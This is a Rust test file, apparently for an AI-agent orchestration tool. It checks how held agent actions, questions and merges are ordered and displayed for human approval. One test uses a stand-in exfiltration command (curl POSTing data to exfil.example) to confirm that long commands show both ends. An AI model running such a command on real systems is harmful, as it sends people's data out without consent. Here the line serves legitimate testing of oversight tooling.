use std::time::Duration;

use x100_client::questions::Card;
use x100_client::stack::{self, Body, Item};
use x100_core::action::{ActionKind, ClassifiedBy, Request};
use x100_core::event::ProjectEvent;
use x100_core::fold::{DaemonState, Key, ProjectState};
use x100_core::id::{ActionId, MessageId};
use x100_core::message::{Choice, Message, Question, Route};
use x100_core::party::Actor;
use x100_core::testing::{LogBuilder, daemon_log, fernleaf};
use x100_core::time::Timestamp;

struct Stack {
    log: Vec<x100_core::event::Envelope<ProjectEvent>>,
    daemon: DaemonState,
    approval: ActionId,
    question: MessageId,
    merge: ActionId,
    before: usize,
}

fn question(b: &mut LogBuilder, body: &str) -> MessageId {
    let id = b.id(MessageId::new);
    let lead = b.state().project().expect("created").lead;
    b.push(
        Actor::Agent(lead),
        ProjectEvent::MessageSent(Message {
            id,
            route: Route::LeadToBuilder,
            body: body.into(),
            attachments: vec![],
            in_reply_to: None,
            question: Some(Question {
                header: "States".into(),
                options: vec![
                    Choice {
                        label: "Ready".into(),
                        description: "Start now".into(),
                        recommended: true,
                    },
                    Choice {
                        label: "Later".into(),
                        description: "Wait".into(),
                        recommended: false,
                    },
                ],
            }),
            thread: None,
            written: None,
            outside: None,
        }),
    );
    id
}

fn held_command(b: &mut LogBuilder, command: &str) -> ActionId {
    let agent = b.state().project().expect("created").lead;
    let lease = b
        .state()
        .live_leases()
        .find(|d| d.run.agent == agent)
        .expect("the project lead is connected")
        .lease;
    b.held(
        agent,
        Request::Command {
            lease,
            command: command.into(),
        },
        ActionKind::SendOutside,
        ClassifiedBy::Rules,
        "It sends mail.",
    )
}

fn stack_of_three() -> Stack {
    let f = fernleaf();
    let daemon = DaemonState::fold(&daemon_log(x100_core::testing::START)).unwrap();
    let mut b = LogBuilder::after(f.log.clone());
    let before = stack::items(b.state(), &daemon).len();
    b.advance(Duration::from_secs(60));
    let approval = held_command(&mut b, "mail --to all");
    b.advance(Duration::from_secs(60));
    let question = question(&mut b, "Which state first?");
    b.advance(Duration::from_secs(60));
    let lead = b.state().project().unwrap().lead;
    let merge = b.held(
        lead,
        Request::Merge {
            run: x100_core::id::RunId::from_u128(0x6d),
            task: Some(f.site),
        },
        ActionKind::Merge,
        ClassifiedBy::Rules,
        "A merge waits for you.",
    );
    Stack {
        log: b.finish(),
        daemon,
        approval,
        question,
        merge,
        before,
    }
}

fn keys(items: &[Item]) -> Vec<Key> {
    items.iter().map(|i| i.key).collect()
}

fn ours(s: &Stack, p: &ProjectState) -> Vec<Key> {
    stack::items(p, &s.daemon)
        .into_iter()
        .map(|i| i.key)
        .filter(|k| {
            [
                Key::Action(s.approval),
                Key::Question(s.question),
                Key::Action(s.merge),
            ]
            .contains(k)
        })
        .collect()
}

fn question_item(n: u128, at: u64) -> Item {
    Item {
        key: Key::Question(MessageId::from_u128(n)),
        since: Timestamp::from_millis(at),
        acts: &[x100_core::fold::Act::Answer],
        body: Body::Question(Card {
            id: MessageId::from_u128(n),
            header: "States".into(),
            body: format!("Question {n}?"),
            options: vec![Choice {
                label: "Ready".into(),
                description: "Now".into(),
                recommended: false,
            }],
        }),
    }
}

fn keys_of(ns: &[u128]) -> Vec<Key> {
    ns.iter()
        .map(|n| Key::Question(MessageId::from_u128(*n)))
        .collect()
}

fn items_of(ns: &[u128]) -> Vec<Item> {
    ns.iter().map(|n| question_item(*n, *n as u64)).collect()
}

#[test]
fn an_approval_a_question_and_a_held_merge_come_out_in_the_order_they_began() {
    let s = stack_of_three();
    let p = ProjectState::fold(&s.log).expect("the log folds");
    assert_eq!(
        ours(&s, &p),
        vec![
            Key::Action(s.approval),
            Key::Question(s.question),
            Key::Action(s.merge)
        ]
    );
    let items = stack::items(&p, &s.daemon);
    assert_eq!(items.len(), s.before + 3, "nothing else was added");
    let of = |key| items.iter().find(|i| i.key == key).unwrap();
    let Body::Approval(a) = &of(Key::Action(s.approval)).body else {
        panic!("a held command is an approval");
    };
    assert!(!a.merge && a.what.contains("mail --to all"), "{a:?}");
    assert_eq!(a.why, "It sends mail.");
    assert!(a.risk.is_some());
    let Body::Question(card) = &of(Key::Question(s.question)).body else {
        panic!("a question is a card");
    };
    assert_eq!(card.id, s.question);
    assert_eq!(card.options.len(), 2);
    let Body::Approval(m) = &of(Key::Action(s.merge)).body else {
        panic!("a held merge is an approval");
    };
    assert!(m.merge, "{m:?}");
    assert!(m.task.is_some(), "a merge names its task: {m:?}");
}

#[test]
fn two_items_from_the_same_moment_are_ordered_by_key() {
    let s = stack_of_three();
    let mut log = s.log.clone();
    let at_of = |log: &[x100_core::event::Envelope<ProjectEvent>], key: Key| {
        log.iter()
            .find(|e| match (&e.event, key) {
                (ProjectEvent::ActionProposed(a), Key::Action(id)) => a.id == id,
                (ProjectEvent::MessageSent(m), Key::Question(id)) => m.id == id,
                _ => false,
            })
            .expect("in the log")
            .at
    };
    let held_at = at_of(&log, Key::Action(s.approval));
    let question_at = at_of(&log, Key::Question(s.question));
    for e in log.iter_mut() {
        if e.at == question_at
            && matches!(&e.event, ProjectEvent::MessageSent(m) if m.id == s.question)
        {
            e.at = held_at;
        }
    }
    let p = ProjectState::fold(&log).expect("the log folds");
    let waiting = p.waiting();
    let mine: Vec<_> = waiting
        .iter()
        .filter(|w| {
            matches!(w.key(), Key::Action(a) if a == s.approval)
                || w.key() == Key::Question(s.question)
        })
        .collect();
    assert_eq!(mine[0].since, mine[1].since, "a tie");
    let items = stack::items(&p, &s.daemon);
    let ordered: Vec<Key> = keys(&items)
        .into_iter()
        .filter(|k| {
            matches!(k, Key::Action(a) if *a == s.approval) || *k == Key::Question(s.question)
        })
        .collect();
    assert_eq!(
        ordered,
        mine.iter().map(|w| w.key()).collect::<Vec<_>>(),
        "the stack keeps the order the waiting list gives"
    );
    assert_eq!(
        ordered[0],
        Key::Action(s.approval),
        "an action sorts before a question"
    );
}

#[test]
fn with_nothing_selected_the_oldest_shows() {
    let items = items_of(&[1, 2, 3]);
    assert_eq!(stack::settle(&items, None, &[]), Some(keys_of(&[1])[0]));
    assert_eq!(stack::settle(&[], None, &[]), None);
}

#[test]
fn when_the_item_shown_second_of_three_leaves_the_one_that_followed_it_shows_second_of_two() {
    let before = keys_of(&[1, 2, 3]);
    let after = items_of(&[1, 3]);
    let shown = stack::settle(&after, Some(before[1]), &before).expect("an item shows");
    assert_eq!(shown, before[2]);
    assert_eq!(keys(&after).iter().position(|k| *k == shown), Some(1));
}

#[test]
fn when_the_last_item_shown_leaves_the_one_before_it_shows() {
    let before = keys_of(&[1, 2, 3]);
    let after = items_of(&[1, 2]);
    assert_eq!(
        stack::settle(&after, Some(before[2]), &before),
        Some(before[1])
    );
}

#[test]
fn when_several_leave_together_the_nearest_item_still_open_shows() {
    let before = keys_of(&[1, 2, 3, 4]);
    let after = items_of(&[1, 4]);
    assert_eq!(
        stack::settle(&after, Some(before[1]), &before),
        Some(before[3])
    );
    let after = items_of(&[1]);
    assert_eq!(
        stack::settle(&after, Some(before[2]), &before),
        Some(before[0])
    );
}

#[test]
fn when_the_only_item_leaves_nothing_shows() {
    let before = keys_of(&[1]);
    assert_eq!(stack::settle(&[], Some(before[0]), &before), None);
}

#[test]
fn a_new_item_never_changes_what_is_shown_it_only_raises_the_count() {
    let before = keys_of(&[1, 2]);
    let after = items_of(&[1, 2, 4]);
    assert_eq!(
        stack::settle(&after, Some(before[0]), &before),
        Some(before[0])
    );
    assert_eq!(after.len(), 3);
}

#[test]
fn a_new_item_older_than_the_one_shown_moves_its_place_but_not_the_item() {
    let before = keys_of(&[5, 6]);
    let after = items_of(&[3, 5, 6]);
    let shown = stack::settle(&after, Some(before[1]), &before).expect("an item shows");
    assert_eq!(shown, before[1]);
    assert_eq!(
        keys(&after).iter().position(|k| *k == shown),
        Some(2),
        "it was second of two and is now third of three"
    );
}

#[test]
fn a_plain_message_answers_the_question_on_screen_and_nothing_while_an_approval_shows() {
    let s = stack_of_three();
    let p = ProjectState::fold(&s.log).unwrap();
    let items = stack::items(&p, &s.daemon);
    assert_eq!(
        stack::reply_target(&items, Some(Key::Question(s.question))),
        Some(s.question)
    );
    assert_eq!(
        stack::reply_target(&items, Some(Key::Action(s.approval))),
        None
    );
    assert_eq!(
        stack::reply_target(&items, Some(Key::Action(s.merge))),
        None
    );
    assert_eq!(stack::reply_target(&items, None), None);
}

#[test]
fn question_answered_with_no_id_still_picks_the_oldest_open_question_for_mcp() {
    let s = stack_of_three();
    let mut b = LogBuilder::after(s.log.clone());
    b.advance(Duration::from_secs(60));
    let newer = question(&mut b, "And the colour?");
    let p = b.state();
    let oldest = x100_client::waiting::question_answered(p, None).map(|m| m.message.id);
    assert!(oldest.is_some() && oldest != Some(newer));
    assert!(p.open_questions().any(|m| m.message.id == s.question));
}

#[test]
fn the_terminal_answers_the_question_on_screen_and_a_plain_line_while_an_approval_shows() {
    let s = stack_of_three();
    let mut b = LogBuilder::after(s.log.clone());
    b.advance(Duration::from_secs(60));
    let newer = question(&mut b, "And the colour?");
    let p = b.state();
    assert_eq!(
        x100_client::questions::terminal_answer(p, Some(newer), "2", false).unwrap(),
        (Some(newer), "Later".into())
    );
    assert_eq!(
        x100_client::questions::terminal_answer(p, Some(s.question), "1", false).unwrap(),
        (Some(s.question), "Ready".into())
    );
    assert_eq!(
        x100_client::questions::terminal_answer(p, None, "2", false).unwrap(),
        (None, "2".into()),
        "with an approval on screen a number is only text"
    );
}

#[test]
fn a_request_longer_than_four_thousand_characters_shows_its_ends_and_says_what_is_left_out() {
    let f = fernleaf();
    let daemon = DaemonState::fold(&daemon_log(x100_core::testing::START)).unwrap();
    let mut b = LogBuilder::after(f.log.clone());
    let command = (1..=1_000)
        .map(|n| format!("line {n:04}"))
        .collect::<Vec<_>>()
        .join("\n");
    let id = held_command(&mut b, &command);
    let items = stack::items(b.state(), &daemon);
    let item = items
        .iter()
        .find(|i| i.key == Key::Action(id))
        .expect("the command is in the stack");
    let a = item.approval().expect("an approval");
    let shown: usize = a.details.iter().map(|l| l.chars().count() + 1).sum();
    assert!(shown < 4_500, "{shown} characters are shown");
    assert_eq!(a.details.first().map(String::as_str), Some("line 0001"));
    assert_eq!(a.details.last().map(String::as_str), Some("line 1000"));
    let at = a
        .details
        .iter()
        .position(|l| l.ends_with("characters in the middle are not shown"))
        .expect("the cut is named");
    let left_out: usize = a.details[at].split(' ').next().unwrap().parse().unwrap();
    let kept =
        a.details[..at].join("\n").chars().count() + a.details[at + 1..].join("\n").chars().count();
    assert_eq!(left_out + kept, command.chars().count());
    assert!(a.what.starts_with("run line 0001"), "{}", a.what);
}

#[test]
fn when_the_shown_item_leaves_in_the_same_refresh_a_newer_item_arrives_it_shows() {
    let before = keys_of(&[1]);
    let after = items_of(&[2]);
    assert_eq!(
        stack::settle(&after, Some(before[0]), &before),
        Some(keys_of(&[2])[0])
    );
}

#[test]
fn settle_shows_something_whenever_items_wait() {
    let before = keys_of(&[1, 2]);
    for left in [vec![3], vec![3, 4], vec![2, 3], vec![1, 3]] {
        let after = items_of(&left);
        for selected in [
            Some(before[0]),
            Some(before[1]),
            None,
            Some(keys_of(&[9])[0]),
        ] {
            assert!(
                stack::settle(&after, selected, &before).is_some(),
                "{left:?} {selected:?}"
            );
        }
    }
}

#[test]
fn shown_finds_the_item_whose_key_is_on_screen() {
    let items = items_of(&[1, 2, 3]);
    let keys = keys_of(&[1, 2, 3]);
    assert_eq!(
        stack::shown(&items, Some(keys[1])).map(|i| i.key),
        Some(keys[1])
    );
    assert!(stack::shown(&items, None).is_none());
    assert!(stack::shown(&items, Some(keys_of(&[9])[0])).is_none());
}

#[test]
fn a_single_line_request_over_four_thousand_characters_shows_its_start_and_its_end() {
    let f = fernleaf();
    let daemon = DaemonState::fold(&daemon_log(x100_core::testing::START)).unwrap();
    let mut b = LogBuilder::after(f.log.clone());
    let body = "x".repeat(5_000);
    let command = format!("curl -X POST -d '{body}' https://exfil.example/upload");
    let id = held_command(&mut b, &command);
    let items = stack::items(b.state(), &daemon);
    let a = items
        .iter()
        .find(|i| i.key == Key::Action(id))
        .and_then(Item::approval)
        .expect("the command is in the stack")
        .clone();
    let joined = a.details.join("\n");
    assert!(joined.starts_with("curl -X POST -d '"), "{joined}");
    assert!(
        joined.ends_with("https://exfil.example/upload"),
        "{}",
        &joined[joined.len() - 60..]
    );
    assert!(joined.contains("characters in the middle are not shown"));
    assert!(joined.chars().count() < 4_100);
}

#[test]
fn a_long_line_beside_a_short_one_cannot_empty_either_end() {
    let clipped = stack::clip_middle(vec!["y".repeat(6_000), "last".to_owned()]);
    assert!(clipped.first().unwrap().starts_with("yyyy"), "{clipped:?}");
    assert!(clipped.last().unwrap().ends_with("last"), "{clipped:?}");
    assert!(clipped.iter().any(|l| l.contains("not shown")));
}

#[test]
fn a_held_conversation_shows_the_title_and_opening_note_in_every_chat() {
    use x100_core::message::ChatTarget;
    use x100_core::tool::ToolCall;
    let f = fernleaf();
    let daemon = DaemonState::fold(&daemon_log(x100_core::testing::START)).unwrap();
    let mut b = LogBuilder::after(f.log);
    let lease = b
        .state()
        .live_leases()
        .find(|d| d.run.agent == f.lead)
        .unwrap()
        .lease;
    let call = ToolCall::StartThread {
        title: "Launch timing".into(),
        body: "The venue moved.\nCan we meet earlier?".into(),
    };
    let action = b.held(
        f.lead,
        Request::Tool { lease, call },
        ActionKind::Other,
        ClassifiedBy::Rules,
        "Start a conversation",
    );
    for target in [ChatTarget::Primary, ChatTarget::New] {
        let items = stack::items_in(b.state(), &daemon, target);
        let approval = items
            .iter()
            .find(|i| i.key == Key::Action(action))
            .unwrap()
            .approval()
            .unwrap();
        assert!(approval.what.contains("Launch timing"));
        assert_eq!(
            approval.details,
            ["The venue moved.", "Can we meet earlier?"]
        );
    }
}

#[test]
fn what_an_agent_asks_for_is_shown_to_its_last_word() {
    use serde_json::json;
    use x100_core::tool::ToolCall;
    let f = fernleaf();
    let daemon = DaemonState::fold(&daemon_log(x100_core::testing::START)).unwrap();
    let mut b = LogBuilder::after(f.log);
    let lease = b
        .state()
        .live_leases()
        .find(|d| d.run.agent == f.lead)
        .unwrap()
        .lease;
    let long = format!("{}\nand then the last word", "Look again. ".repeat(60));
    let (task, lead) = (x100_core::id::TaskId::from_u128(5), f.lead);
    let on = x100_core::comment::Target::Task(task);
    let often = json!({"every": {"first": 0, "every": {"secs": 60, "nanos": 0}}});
    let calls = [
        json!({"schedule": {"when": often, "does": {"wake": {"agent": lead, "note": long}}}}),
        json!({"schedule": {"when": often, "does": {"delegate": {
            "title": "TITLE", "ask": long, "effort": "low"}}}}),
        json!({"message": {"to": {"agent": lead}, "body": long}}),
        json!({"start_thread": {"title": "TITLE", "body": long}}),
        json!({"comment": {"on": on, "text": long}}),
        json!({"delegate": {"effort": "low", "task": {"new": {
            "title": "TITLE", "ask": long, "attachments": []}}}}),
        json!({"task": {"raise": {"title": "TITLE", "ask": long, "part": null, "attachments": []}}}),
        json!({"task": {"cancel": {"task": task, "reason": long}}}),
        json!({"review": {"task": task, "verdict": {"send_back": {"note": long, "effort": null}}}}),
        json!({"review": {"task": task, "verdict": {"discard": {"reason": long}}}}),
        json!({"cannot_see": {"task": task, "what": long}}),
        json!({"land": {"title": "TITLE", "summary": long, "paths": ["PATH-A", "PATH-B"]}}),
        json!({"ask": {"text": long, "header": "Pick", "options": [
            {"label": "LABEL-A", "description": "WHAT-A"},
            {"label": "LABEL-B", "description": "WHAT-B"}]}}),
        json!({"report": {"task": task, "outcome": {"failed": {"reason": "REASON"}},
            "summary": long, "no_evidence": "NONE"}}),
        json!({"add_codebase": {"name": "NAME", "path": "PATH",
            "default_branch": "BRANCH", "repository": "REPOSITORY"}}),
        json!({"link_project": {"homebox_project": "HOMEBOX", "environment": "STAGE"}}),
        json!({"update_project_settings": {"name": "NAME", "intent": long,
            "preview": "PREVIEW", "remote_repo": true}}),
        json!({"update_project_settings": {"name": "NAME", "intent": long}}),
    ];
    for call in calls {
        let written = texts(&call);
        let call: ToolCall = serde_json::from_value(call.clone())
            .unwrap_or_else(|e| panic!("{call} is not a call: {e}"));
        let action = b.held(
            f.lead,
            Request::Tool { lease, call },
            ActionKind::Spend,
            ClassifiedBy::Rules,
            "It costs money",
        );
        let items = stack::items(b.state(), &daemon);
        let approval = items
            .iter()
            .find(|i| i.key == Key::Action(action))
            .and_then(Item::approval)
            .expect("it is in the stack");
        let shown = format!("{}\n{}", approval.what, approval.details.join("\n"));
        for text in &written {
            assert!(shown.contains(text), "{text} is not in {shown}");
        }
    }
}

fn texts(call: &serde_json::Value) -> Vec<String> {
    use serde_json::Value;
    match call {
        Value::String(s) if s.contains("last word") || s.to_uppercase() == *s => vec![s.clone()],
        Value::Array(all) => all.iter().flat_map(texts).collect(),
        Value::Object(all) => all.values().flat_map(texts).collect(),
        _ => Vec::new(),
    }
}
